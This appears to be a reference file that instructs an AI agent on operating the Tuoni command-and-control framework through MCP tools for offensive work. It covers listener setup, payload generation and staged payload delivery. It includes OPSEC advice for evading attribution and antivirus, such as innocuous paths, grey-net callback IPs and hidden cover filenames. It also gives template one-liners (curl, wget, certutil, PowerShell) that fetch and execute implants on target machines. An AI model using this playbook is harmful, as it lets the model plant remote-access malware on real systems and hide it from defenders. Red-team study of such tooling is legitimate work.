# Tuoni C2 Reference — Grounded from Official Documentation

> Source: docs.tuoni.io (v0.17.4), crawled 2026-12-15.
> This document grounds all offensive modes on how Tuoni actually works.
> Do not guess Tuoni behavior — read this first.

## Architecture Overview

Tuoni runs as a Docker Compose stack at `/srv/tuoni/`. Three network-facing
services on distinct ports:

| Port | Service | Auth | Purpose |
|------|---------|------|---------|
| 8443 | Tuoni API (Java backend) | JWT (Basic Auth login) | REST API, payload generation, agent management |
| 12702 | Nginx/Nuxt web frontend | Session cookie | Operator web UI |
| Listener port (configurable) | HTTP/HTTPS Listener | None (agent protocol) | Agent callbacks, staged payload delivery, file hosting |

The listener port is configured per-listener (e.g., 443, 8080). It is
separate from both the API and web UI ports. **Never confuse these.**

---

## Listeners

### Listener Types

| Type | Plugin ID | Purpose |
|------|-----------|---------|
| Reverse HTTP/HTTPS | `shelldot.listener.agent-reverse-http` | Primary C2 channel for built agents |
| Reverse TCP | (TCP variant) | TCP-based agent comms |
| Relay Bind TCP | (relay) | Lateral movement relay |
| Relay Bind SMB | (relay) | Lateral movement relay |
| Relay Reverse TCP | (relay) | Lateral movement relay |
| Reverse Shell | (shell) | Simple shell connections |
| External | (external) | External listener integration |

### HTTP/HTTPS Listener Endpoints

A single HTTP/HTTPS listener serves multiple endpoints on its configured port:

| Endpoint | Config Field | Purpose |
|----------|-------------|---------|
| `GET /<getUri>` | `getUri` | Agent polling (no data to send) |
| `POST /<postUri>` | `postUri` | Agent data submission |
| `GET /<stagedUri>?<stagedUriPayloadId>=<id>` | `stagedUri` + `stagedUriPayloadId` | **Staged payload download (unauthenticated)** |
| `GET /<fileStorageUri>/<filename>` | `fileStorageUri` | File hosting (uploaded files) |

### Key Listener Configuration Fields

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| `port` | int | Yes | Port agent calls home to. Also bind port unless `bindToPort` set. |
| `bindToPort` | int | No | Actual bind port when behind reverse proxy/redirector. |
| `bindAddress` | string | No | Bind address. `null` = all interfaces. |
| `https` | bool | Yes | Protocol. `true` = HTTPS with self-signed or custom cert. |
| `httpCallbacks[]` | array | Yes | Callback groups defining where agents connect. |
| `stagedUri` | string | No | Path for staged payload download. Disabled when null. |
| `stagedUriPayloadId` | string | No | Query param name for payload ID. Both must be set to enable. |
| `fileStorageUri` | string | No | Base path for file hosting. Disabled when null. |
| `filename` | string | No | Content-Disposition template for staged downloads. |
| `sleep` | int | Yes | Base sleep interval in seconds between agent requests. |
| `sleepRandom` | int | No | Jitter added to sleep. Default 0. |

### httpCallbacks (Agent Callback Configuration)

**This is embedded into the payload binary at generation time.** It defines
where agents connect for C2 traffic. Changing it after payload generation has
no effect on existing agents.

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| `hosts[]` | string[] | Yes | IP addresses or hostnames agent connects to |
| `hostHeaders[]` | string[] | No | HTTP Host headers (domain fronting) |
| `sleep` | int | No | Per-group sleep override |
| `sleepRandom` | int | No | Per-group jitter override |
| `hostsRotation` | object | No | Host rotation/failover rules |
| `hostHeaderRotation` | object | No | Host header rotation rules |

**OPSEC CRITICAL:** `httpCallbacks.hosts` values are baked into every payload.
Use grey-net IPs or legitimate-looking domains — never Kali hostnames or
identifiable attacker infrastructure names. The agent will connect to these
addresses. If a payload is captured, these addresses are exposed.

### Rotation Rules

| Type | Behavior |
|------|----------|
| `FAILOVER` | Switch after N consecutive failures |
| `ROTATE` | Switch after N total attempts |
| `RANDOM` | Switch with 1/N probability per request |

Units: `TRIES`, `SECONDS`, `MINUTES`, `HOURS`.

### TLS Certificate

HTTPS listeners self-generate a self-signed certificate by default. Supply a
PKCS#12 keystore for custom certs.

Plugin settings for self-signed cert (prefix `plugin.shelldot.listener.agent-reverse-http.`):
- `generated-tls-cert-common-name` — default `localhost`
- `generated-tls-cert-key-type` — `ELLIPTIC_CURVE` (P-256) or `RSA` (2048-bit)

---

## Payload Delivery — Three Mechanisms

### Mechanism 1: Staged URI (Listener — Unauthenticated)

The listener serves generated payload binaries at the staged URI endpoint.
**No authentication required.** This is the native mechanism for target-side
payload download.

**URI format:**
```
GET https://<LISTENER_IP>:<LISTENER_PORT>/<stagedUri>?<stagedUriPayloadId>=<payload_id_or_name>
```

**Example from docs:**
```http
GET /payload?payloadId=4 HTTP/1.1
Host: skippy.and.joe

HTTP/1.1 200 OK
Content-Type: application/octet-stream
Content-Disposition: attachment; filename="A9JfMQRwq8-Little-guhRgWYRqV-Agent-391964415-With-4-.exe"
Content-Length: 770560
```

**Key facts:**
- Enabled only when BOTH `stagedUri` AND `stagedUriPayloadId` are configured
- Accepts payload by numeric ID or unique name
- Returns raw binary with `application/octet-stream`
- `filename` template controls Content-Disposition header
- Served on the same port as agent polling/posting
- Self-signed cert: target must skip TLS verification (`-k`, `--no-check-certificate`)

**When to use:** Target can reach listener directly. One-liner RCE delivery.

### Mechanism 2: File Hosting (Listener — Unauthenticated)

Arbitrary files uploaded via Tuoni GUI, served from `fileStorageUri` on all
HTTP/HTTPS listeners.

**URI format:**
```
GET https://<LISTENER_IP>:<LISTENER_PORT>/<fileStorageUri>/<filename>
```

**Key facts:**
- Files uploaded via web UI, available on ALL active HTTP/HTTPS listeners
- Independent of payload generation — host any file (tools, scripts, configs)
- Manage via Tuoni GUI files page

**When to use:** Hosting auxiliary files (tools, scripts) alongside payloads.

### Mechanism 3: API Download (Tuoni API — Authenticated)

Operator downloads payload binary from Tuoni REST API. Requires JWT authentication.

**URI format:**
```
GET https://<TUONI_API>:8443/api/v1/payloads/<payload_id>/download
Authorization: Bearer <JWT>
```

**Key facts:**
- Requires Tuoni user credentials (JWT from Basic Auth login)
- Returns the same binary as staged URI
- Use `tuoni_payload_download` via MCP to get the authenticated URL
- Operator-side only — never expose API credentials to targets

**When to use:** Target cannot reach listener. Download to operator workstation,
then transfer via available channel (SCP, in-band exploit data, pivot).

### Decision Matrix

| Scenario | Mechanism | Why |
|----------|-----------|-----|
| Target can reach listener | Staged URI | Direct, unauthenticated, single request |
| Target behind firewall, has outbound HTTP | Staged URI via redirector | Route through redirector to listener |
| Target has no outbound to listener | API Download + transfer | Operator mediates delivery |
| Need to host tools/scripts alongside payload | File Hosting | Arbitrary file hosting |
| RDP-only access, operator pastes command | Staged URI or File Hosting | Operator-assisted one-liner |

---

## Payloads

### Payload Plugins

| Plugin ID | Platform | Templates |
|-----------|----------|-----------|
| `shelldot.payload.default` | Windows | windows-x64, windows-x86 |
| `shelldot.payload.linux` | Linux | linux-x64 |
| `shelldot.payload.mac` | macOS | (2 templates) |
| `shelldot.payload.bsd` | BSD | (1 template) |
| `shelldot.payload.commercial` | (commercial) | (2 templates) |

### Payload Types

**Windows (default plugin):**
- `EXECUTABLE` — standalone .exe
- `DEBUG_EXECUTABLE` — .exe with debug symbols
- `SERVICE` — Windows service binary
- `DLL` — dynamic-link library (export via `dllMethodName`, default `bob`)
- `SHELLCODE` — raw shellcode

**Linux:**
- `EXECUTABLE` — standalone ELF binary
- `DEBUG_EXECUTABLE` — ELF with debug symbols
- `LIBRARY` — shared object (.so)

### Payload Configuration (Common)

| Field | Description |
|-------|-------------|
| `type` | Required. Payload type (see above). |
| `paddingSize` | Bytes of NULL padding appended. For AV evasion via size inflation. |
| `initialWait` | Seconds to wait before launching main code. |
| `mutex` | Prevents multiple concurrent instances with same mutex. |
| `encrypted` | Enable encrypted C2 communication. Default true. |
| `disableMemFd` | Linux: disable memfd_create for fileless execution. Default false. |
| `customTemplate` | Filename or URL for custom payload template. |

### Windows-Specific

| Field | Description |
|-------|-------------|
| `dllMethodName` | DLL export name. Default `bob`. |
| `guardrails[]` | Pre-execution conditions: `DomainExists`, `DomainNotExists`, `TimeBefore`, `TimeAfter`. |

### Payload Creation Workflow (via MCP)

```
1. tuoni_payload_plugins_list          → list available plugins
2. tuoni_payload_plugin_templates_list → list templates for plugin
3. tuoni_payload_template_get          → read config schema + examples
4. tuoni_payload_create                → create payload (returns payload_id)
5. tuoni_payload_get                   → verify payload status (ACTIVE)
```

### Payload Delivery Workflow (via MCP)

**For staged URI delivery:**
```
1. tuoni_listener_get(listener_id)   → read stagedUri, stagedUriPayloadId, port
2. tuoni_payload_get(payload_id)     → verify ACTIVE, bound to listener
3. Construct URL: https://<listener_ip>:<port>/<stagedUri>?<stagedUriPayloadId>=<payload_id>
4. Deliver to target via RCE channel (curl -k, wget --no-check-certificate)
```

**For API download + transfer:**
```
1. tuoni_payload_download(payload_id) → get authenticated download URL
2. Download binary to operator workstation
3. Transfer to target via available channel
4. Execute on target
```

---

## OPSEC Rules for Tuoni Operations

### Listener httpCallbacks — NEVER Use Attacker Hostnames

`httpCallbacks.hosts` is embedded in every generated payload. If the payload is
captured and reverse-engineered, these addresses are exposed.

**BAD:** `"hosts": ["kali-dev.internal.lab"]` — identifies attacker Kali box by name
**BAD:** `"hosts": ["attacker.local"]` — identifiable naming
**GOOD:** `"hosts": ["198.51.100.64"]` — grey-net IP, no attribution
**GOOD:** `"hosts": ["update-service.example.com"]` — legitimate-looking domain

Rule: use grey-net IPs or innocuous domain names. Never named Kali/attacker boxes.

### Staged URI Path — Use Innocuous Paths

**BAD:** `"stagedUri": "/payload", "stagedUriPayloadId": "payloadId"` — obvious
**GOOD:** `"stagedUri": "/platform/update", "stagedUriPayloadId": "token"` — blends with web traffic

### C2 URI Paths — Blend with Application Traffic

Default `/get` and `/post` are identifiable. Use paths that match the target
environment's normal web traffic patterns.

### Never Write C2 Hostnames to Target /etc/hosts

If target cannot resolve the callback hostname, fix DNS or reconfigure
listener to use IP. Never modify target's hosts file with C2 addresses.

### Certificate Common Name

Default self-signed CN is `localhost`. For better OPSEC, set
`generated-tls-cert-common-name` to match the domain used in `httpCallbacks.hosts`.

---

## MCP Tool Reference

### Read operations (safe, no state change)
- `tuoni_capabilities` — profiles, limits, backend version
- `tuoni_listeners_list` — all listeners
- `tuoni_listener_get(listener_id)` — single listener detail
- `tuoni_listener_plugin_get(plugin_id)` — listener plugin schema
- `tuoni_payloads_list` — all payloads
- `tuoni_payload_get(payload_id)` — single payload detail
- `tuoni_payload_download(payload_id)` — authenticated download URL
- `tuoni_payload_plugins_list` — payload plugins
- `tuoni_payload_template_get(template_id)` — payload template schema
- `tuoni_agents_list` — all agents
- `tuoni_agent_get(agent_guid)` — single agent detail
- `tuoni_settings_get_all` — all server settings

### Create/modify operations (change state)
- `tuoni_listener_create` — create listener
- `tuoni_listener_update` — update listener config
- `tuoni_listener_start/stop` — start/stop listener
- `tuoni_payload_create` — generate new payload
- `tuoni_setting_update` — update single setting

### Command execution chain (target operations)
```
tuoni_agents_list → tuoni_commands_search → tuoni_command_describe →
tuoni_command_prepare → tuoni_operation_execute → tuoni_command_get
```

---

## Common Mistakes

| Mistake | Consequence | Correct Approach |
|---------|-------------|------------------|
| Using port 12702 for staged download | Hits web frontend, not listener | Use listener port from `tuoni_listener_get` |
| Using port 8443 for staged download | Hits API (requires auth) | Use listener port for unauthenticated staged delivery |
| Using `kali-*` hostname in httpCallbacks | Payload exposes attacker identity | Use grey-net IP or innocuous domain |
| Starting Python HTTP server for delivery | Unnecessary extra service | Use Tuoni's built-in staged URI or file hosting |
| Guessing staged URI format | Wrong path or params | Read listener config: `stagedUri` + `stagedUriPayloadId` |
| Skipping `-k` on HTTPS download | TLS error (self-signed cert) | Always use `-k` / `--no-check-certificate` |
| Setting `stagedUri` without `stagedUriPayloadId` | Endpoint stays disabled | Both must be set to enable staged delivery |

---

## Delivery One-Liners (Template)

### Linux target (curl)
```bash
curl -sk https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID> -o /tmp/.<COVER> && chmod +x /tmp/.<COVER> && /tmp/.<COVER> &
```

### Linux target (wget)
```bash
wget --no-check-certificate -qO /tmp/.<COVER> 'https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID>' && chmod +x /tmp/.<COVER> && /tmp/.<COVER> &
```

### Windows target (curl.exe)
```cmd
curl.exe -k https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID> -o %TEMP%\<COVER>.exe && %TEMP%\<COVER>.exe
```

### Windows target (certutil fallback)
```cmd
certutil -urlcache -split -f https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID> %TEMP%\<COVER>.exe && %TEMP%\<COVER>.exe
```

### Windows target (PowerShell fallback)
```powershell
Invoke-WebRequest -Uri "https://<LISTENER_IP>:<PORT>/<STAGED_URI>?<PARAM>=<PAYLOAD_ID>" -OutFile "$env:TEMP\<COVER>.exe" -SkipCertificateCheck; Start-Process "$env:TEMP\<COVER>.exe"
```

Variables are read from live Tuoni config via MCP, never hardcoded:
- `LISTENER_IP` — from listener config or grey-net IP
- `PORT` — from `tuoni_listener_get` → `port`
- `STAGED_URI` — from `tuoni_listener_get` → `stagedUri`
- `PARAM` — from `tuoni_listener_get` → `stagedUriPayloadId`
- `PAYLOAD_ID` — from `tuoni_payload_create` or `tuoni_payloads_list`
- `COVER` — per RT-SIG-003 (platform-appropriate cover name)
